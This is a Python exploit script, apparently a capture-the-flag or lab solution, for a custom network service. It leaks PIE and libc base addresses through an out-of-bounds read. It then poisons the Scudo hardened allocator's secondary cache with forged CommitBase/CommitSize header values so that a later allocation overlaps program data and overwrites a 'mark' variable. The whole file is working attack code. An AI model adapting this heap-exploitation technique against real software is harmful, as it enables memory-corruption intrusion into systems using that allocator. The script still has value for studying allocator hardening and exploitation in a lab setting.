#!/usr/bin/env python3
"""Leak PIE/libc, poison the Scudo secondary cache and show that mark is overwritten."""
import struct
import sys
from client import Remote, parse_id

OFF_ENTRY_CALLBACK = 0x28E0
OFF_PACKET = 0x9810
OFF_WS_VIEW = 0xC000
OFF_LIBC_WRITE = 0x11C7F0


def p64(x):
    return struct.pack("<Q", x)


def main():
    r = Remote()
    links, nodes = [], []
    for i in range(14):
        links.append(parse_id(r.cmd("assign LEAK%02d" % i)))
    for i in range(14):
        nodes.append(parse_id(r.cmd("register 128")))
    pie = libc = None
    for nid in nodes:
        out = r.cmd("audit %d -512 512" % nid)
        data = out[:-1] if out.endswith(b"\n") else out
        m = data.find(b"LINK!!")
        if m >= 0x20 and m - 0x20 + 0x48 <= len(data):
            base = m - 0x20
            selfp, cb, wr = struct.unpack_from("<QQQ", data, base + 0x28)
            if (cb & 0xFFF) == 0x8E0 and (wr & 0xFFF) == 0x7F0:
                pie, libc = cb - OFF_ENTRY_CALLBACK, wr - OFF_LIBC_WRITE
                break
    print("[*] PIE  = %#x" % pie)
    print("[*] libc = %#x" % libc)
    print()
    out = r.cmd("reserve 131072")
    rid = parse_id(out)
    print("$ reserve 131072")
    print(out.decode("latin1").strip())
    commit_base = pie + OFF_PACKET
    commit_size = 0x20000 + 0xC030 - OFF_PACKET
    out = r.cmd_payload("calibrate %d -48 16" % rid, p64(commit_base) + p64(commit_size))
    print("$ calibrate 0x%x -0x30 0x10   (CommitBase=%#x, CommitSize=%#x)"
          % (rid, commit_base, commit_size))
    print(out.decode("latin1").strip())
    out = r.cmd("release %d" % rid)
    print("$ release 0x%x" % rid)
    print(out.decode("latin1").strip())
    out = r.cmd("reserve 131072")
    tid = parse_id(out)
    print("$ reserve 131072")
    print(out.decode("latin1").strip())
    info = r.cmd("info").decode("utf-8", "replace")
    print("$ info")
    for line in info.splitlines():
        if "mark" in line or "objects" in line or "packet" in line:
            print("  " + line.strip())
    alloc_pos = (commit_base + commit_size - 0x20000) & ~0xF
    print()
    print("[*] AllocPos = roundDown(%#x + %#x - 0x20000, 16) = %#x"
          % (commit_base, commit_size, alloc_pos))
    print("[*] HeaderPos = AllocPos - 0x40 = %#x" % (alloc_pos - 0x40))
    print("[*] header CommitBase field at %#x = workspace_view() -> mark = packet"
          % (alloc_pos - 0x40 + 0x10))
    print("[*] trigger reserve id = 0x%x, mark set = %s" % (tid, "mark     set" in info))
    r.close()
    return 0


if __name__ == "__main__":
    sys.exit(main())
